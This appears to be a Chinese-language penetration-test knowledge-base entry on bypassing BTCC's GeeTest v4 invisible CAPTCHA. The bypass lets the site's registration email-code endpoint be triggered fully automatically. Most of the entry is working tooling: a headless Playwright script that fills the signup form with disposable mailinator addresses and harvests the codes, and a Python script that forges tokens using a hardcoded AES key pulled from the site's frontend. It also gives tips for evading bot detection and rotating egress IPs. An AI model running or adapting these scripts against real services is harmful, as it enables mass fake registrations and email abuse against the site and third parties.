# BTCC 注册发码人机校验（GeeTest v4 无感）自动化通过

结论：`/v2/common/sendOptCode` 的人机校验门只要求"真实浏览器里把 GeeTest SDK 跑起来"，
而该 captchaId 是无感模式（ai/adaptive），SDK 自己出票 → 自动化浏览器零交互即可通过并发码。
不是破解了极验算法，是"无感模式本来就不需要人"。

## 0. 目标指纹（换资产先确认这三点，全中才按本打法走）

| 观察点 | 期望 | 本目标实测 |
|---|---|---|
| `GET /v2/common/getFoParamConfig`（匿名） | 200，data 里有 `send_captcha_type.content == "2"` | `{"send_captcha_type":{"content":"2"},"send_captcha_type_app":{"content":"2"}}` |
| 注册页加载的验证码 SDK 域 | `static.geetest.com/v4/gt4.js` + `gcaptcha4.geetest.com` | 是，captchaId=`b0eeaa14630b0258ff46e8883aeb732c` |
| `gcaptcha4.geetest.com/load` 响应 | `captcha_type=ai` 且 `captcha_mode=adaptive` | `{"status":"success","data":{"captcha_type":"ai","captcha_mode":"adaptive",...}}` |

若 `send_captcha_type` 不是 2，或 /load 返回 slide/click，则本目标不适用（见第 5 节）。

## 1. 前置

- 能出网到 `www.btcc.com`、`static.geetest.com`、`gcaptcha4.geetest.com` 的浏览器环境。
  本目标 **headless Chromium（playwright chromium-1255）即可**，启动参数：
  `--no-sandbox --disable-dev-shm-usage --disable-blink-features=AutomationControlled --ignore-certificate-errors`
  （先试 headless；被降级成 slide 再退到 Xvfb+headed+真实 Chrome）。
- 一个可读的一次性邮箱（本次用 mailinator public inbox；mail.tm 亦可）。
- 无需账号 / Cookie / token。

## 2. 最小复现链路（判据全部来自抓包）

1. 匿名 `GET https://www.btcc.com/v2/common/getFoParamConfig` → 确认 `send_captcha_type=2`。
2. 打开 `https://www.btcc.com/register`，填 `input[type=email]` 一次性邮箱、`input[type=password]` 随机强口令，
   点 `Register now`（exact）→ 页面自动 init GeeTest：
   `gcaptcha4.geetest.com/load?...captcha_id=b0eeaa14630b0258ff46e8883aeb732c...`
   → `{"captcha_type":"ai","captcha_mode":"adaptive"}`
3. **不发送任何 mouse/keyboard 事件**，等 10~15s：
   `gcaptcha4.geetest.com/verify` → `{"status":"success","data":{"result":"success","seccode":{"captcha_id","lot_number","pass_token","gen_time","captcha_output"}}}`
   页面侧 `gt4Captcha.getValidate()` 同步给出完整五要素。
4. 页面（也可自己拼）发出：
   ```
   POST https://www.btcc.com/v2/common/sendOptCode
   Content-Type: application/json
   Origin: https://www.btcc.com
   Referer: https://www.btcc.com/register
   {"codeType":"EMAIL","validateType":"OPEN_ACCOUNT","email":"<inbox>@mailinator.com","lang":"en_US",
    "validate":"{\"captcha_id\":\"b0eeaa14630b0258ff46e8883aeb732c\",\"lot_number\":\"...\",\"pass_token\":\"...\",\"gen_time\":\"...\",\"captcha_output\":\"...\"}",
    "extra":{"trackParameters":"..."}}
   ```
   → `HTTP 200 {"code":"OK","msg":"success","ok":true}`
5. 读邮箱：`GET https://api.mailinator.com/api/v2/domains/public/inboxes/<inbox>`
   → `{"msgs":[{"fromfull":"noreply@otp.btcc.com","subject":"0019 is Your Sign-Up Verification Code",...}]}`
   （4 位码在 subject 里，`noreply@otp.btcc.com` 是发码方指纹）

## 3. 脚本 A：node + Playwright，零交互取票 + 触发发码

```js
// btcc_sendcode.js  —— node btcc_sendcode.js <inbox>@mailinator.com
const { chromium } = require('/root/.npm/_npx/86170c4cd1c5da32/node_modules/playwright');
const { execSync } = require('child_process');

const EMAIL = process.argv[2] || ('btcc_' + Date.now() + '@mailinator.com');
const PWD   = process.env.TEST_PWD;   // 每次随机生成强口令，别用固定弱口令
const inbox = EMAIL.split('@')[0];
const UA = process.env.ARTEX_UA;      // 桌面 Chrome UA，别用默认 HeadlessChrome

function latestMail() {
  const out = execSync(
    `curl -sS -m 20 -H "User-Agent: $ARTEX_UA" "https://api.mailinator.com/api/v2/domains/public/inboxes/${inbox}"`,
    { encoding: 'utf8' });
  return JSON.parse(out).msgs || [];
}

(async () => {
  const browser = await chromium.launch({
    executablePath: '/root/.cache/ms-playwright/chromium-1255/chrome-linux64/chrome',
    headless: true,
    args: ['--no-sandbox','--disable-dev-shm-usage',
           '--disable-blink-features=AutomationControlled','--ignore-certificate-errors']
  });
  const ctx = await browser.newContext({
    userAgent: UA, locale: 'en-US', timezoneId: 'Asia/Shanghai',
    viewport: { width: 1366, height: 900 }, ignoreHTTPSErrors: true,
    // proxy: { server: 'http://<proxy>', username: '<u>', password: '<REDACTED>' }  // 需要固定出口时加
  });
  const page = await ctx.newPage();

  // 观察三件事：/load 的策略、/verify 的出票、sendOptCode 的响应
  page.on('response', async r => {
    const u = r.url();
    if (u.includes('gcaptcha4.geetest.com/load') || u.includes('gcaptcha4.geetest.com/verify')
        || u.includes('/v2/common/sendOptCode') || u.includes('/v2/common/getFoParamConfig')) {
      let b = ''; try { b = (await r.text()).slice(0, 600); } catch (e) {}
      console.log('>>RESP', r.status(), u.slice(0, 120), '::', b.replace(/\s+/g, ' '));
    }
  });
  page.on('request', req => {
    if (req.url().includes('/v2/common/sendOptCode'))
      console.log('>>REQ', req.method(), (req.postData() || '').slice(0, 900));
  });

  await page.goto('https://www.btcc.com/register', { waitUntil: 'domcontentloaded', timeout: 45000 });
  await page.waitForSelector('input[type=email]', { timeout: 20000 });
  await page.locator('input[type=email]').first().fill(EMAIL);
  await page.locator('input[type=password]').first().fill(PWD);
  await page.waitForTimeout(400);
  await page.getByText('Register now', { exact: true }).first().click({ timeout: 10000 });
  console.log('CLICKED', EMAIL);

  // 等验证码页（同时也就等价于"发码已成功"）
  let seen = false;
  for (let i = 0; i < 30; i++) {
    await page.waitForTimeout(2000);
    if (page.url().includes('verification') ||
        /verification code/i.test(await page.evaluate(() => document.body.innerText))) { seen = true; break; }
  }
  console.log('VERIF-PAGE', seen, page.url());

  // 读一次性邮箱取 4 位码（可读 => 服务端确实投递了）
  for (let i = 0; i < 10; i++) {
    const m = latestMail().find(x => /verification code/i.test(x.subject || ''));
    if (m) { console.log('MAIL', m.subject, '| from', m.fromfull); break; }
    await page.waitForTimeout(3000);
  }
  await browser.close();
})();
```

要点：
- 不要主动去 `showCaptcha()` 或拖拽，无感模式的票据是 SDK 自己拿的；
- 想直接从浏览器取票也可：`page.evaluate(() => gt4Captcha.getValidate())`，或挂 response 监听解析 `/verify` 的 `data.seccode`；
- 票据**单次有效 + 秒级时效**，用完即弃，不要缓存。

## 4. 脚本 B：python requests 阴性对照（证明门真的存在）

同出口、串行 ≥4s，避免限频干扰判断。

```python
#!/usr/bin/env python3
# 负控：无票 / 垃圾票 / 结构伪造 / 前端硬编码降级令牌 —— 全部应回 10038
import json, time, sys, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE = "https://www.btcc.com"
S = requests.Session()
S.headers.update({
    "User-Agent": "<桌面 Chrome UA>",
    "Accept": "application/json, text/plain, */*",
    "Origin": BASE, "Referer": BASE + "/register",
    "Content-Type": "application/json",
})

def aes_ecb_hex(txt, key="GTS2BTCCLOGIN123"):     # 前端降级令牌的签名算法（bundle 静态还原）
    return AES.new(key.encode(), AES.MODE_ECB).encrypt(pad(txt.encode(), 16)).hex()

def send(tag, body, extra=None):
    h = dict(S.headers); h.update(extra or {})
    r = S.post(BASE + "/v2/common/sendOptCode", data=json.dumps(body), headers=h, timeout=30)
    print(f"[{tag}] HTTP {r.status_code} :: {r.text[:400]}")
    return r

EMAIL = sys.argv[1] if len(sys.argv) > 1 else "btcc_%d@mailinator.com" % int(time.time())
base = {"codeType": "EMAIL", "validateType": "OPEN_ACCOUNT", "email": EMAIL, "lang": "en_US"}

send("CTRL_NO_VALIDATE", dict(base)); time.sleep(4)

b = dict(base); b["validate"] = "deadbeef" * 4
send("CTRL_GARBAGE", b); time.sleep(4)

b = dict(base); b["validate"] = "b.HH..."   # 前端离线降级长串常量，从 reg bundle 里 grep 得（前缀 QjGAuvo...）
ts = str(int(time.time() * 1000))
send("FALLBACK_HH", b, {"ts": ts, "sign": aes_ecb_hex(ts)}); time.sleep(4)

b = dict(base)
b["validate"] = json.dumps({"lot_number": "1" * 32, "captcha_output": "abcd",
                            "pass_token": "ef" * 16, "gen_time": str(int(time.time()))})
send("GEETEST_SHAPE_BOGUS", b)
```

## 5. 判据总表

| 场景 | 期望结果 | 含义 |
|---|---|---|
| 浏览器零交互（无 mouse/keyboard 事件） | `/verify` success + `getValidate()` 有五要素 | 无感模式自动出票 |
| 带真票 POST sendOptCode | `200 {"code":"OK","msg":"success"}` + 邮箱收到 `noreply@otp.btcc.com` 的码 | 人机校验通过，发码成功 |
| 无 validate | `{"code":"10038","msg":"图形验证码校验失败"}` | 服务端确实校验 |
| 垃圾 validate / GeeTest 结构伪造 | 10038 | 不能用假票 |
| 前端降级令牌 b.HH + `ts` + `sign=AES-ECB(ts,"GTS2BTCCLOGIN123")` | 10038 | 前端硬编码回退路被服务端拒，不能离线伪造 |
| 同一张真票二次使用 | 预期 10038（单次有效） | 每请求都要重新取票 |

**只有"真票 200 / 假票 10038"同时成立，才算本结论成立。**

## 6. 失败时的常见原因

- 拿不到票、/load 返回 slide/click → 该 captchaId 对当前出口 IP/UA 升级了风控；
  换干净出口或换真实桌面指纹重试，不要硬解滑块。
- headless 被判定 → 换 Xvfb + headed + 真实 Chrome，去掉 `--enable-automation`；
  本目标 headless 可通过，但换目标不一定，先试再退。
- /load 都请求不到 → `static.geetest.com` / `gcaptcha4.geetest.com` 出网被拦。
- `validate` 必须是 **JSON 字符串**；传对象、字段名大小写不对（`captcha_id` 等）都会落 10038。
- 10038 但票是刚取的 → 票据已过期/被复用；立刻重取。
- 直连 `/v2/common/genSliderCaptcha`、`/v2/common/checkSliderCaptcha` 得 Cloudflare 403
  （`__CF$cv$params` 挑战页）属正常，不影响本链路 —— 本链路走的是页面内真实浏览器请求。

## 7. 边界（别越界写结论）

- 已证实：**发码环节的人机校验可被自动化零交互通过**，且能向任意一次性邮箱投递验证码
  （即邮件通道无白名单、无域名限制）。
- 未证实：本轮未跑完 `createAccount_8_3_0`，未取得账号 token，
  所以"能注册出有效账号/有效会话"不能写进报告；要写需补完验证码后的建号步骤并拿到可用会话。
- 严重度定 low：绕过的是人机校验（反自动化控制），不直接等于越权或资金风险；
  若后续建号可成，再评估批量账号带来的业务风险。
- 关联：通用手法见 kb#4225「GeeTest v4 无感模式零交互自动出票」（不同目标，
  该例需 headed，本例 headless 亦可）；BTCC 其他面见 kb#14950（APK 硬编码）、kb#14997（邀请码 PII 链）。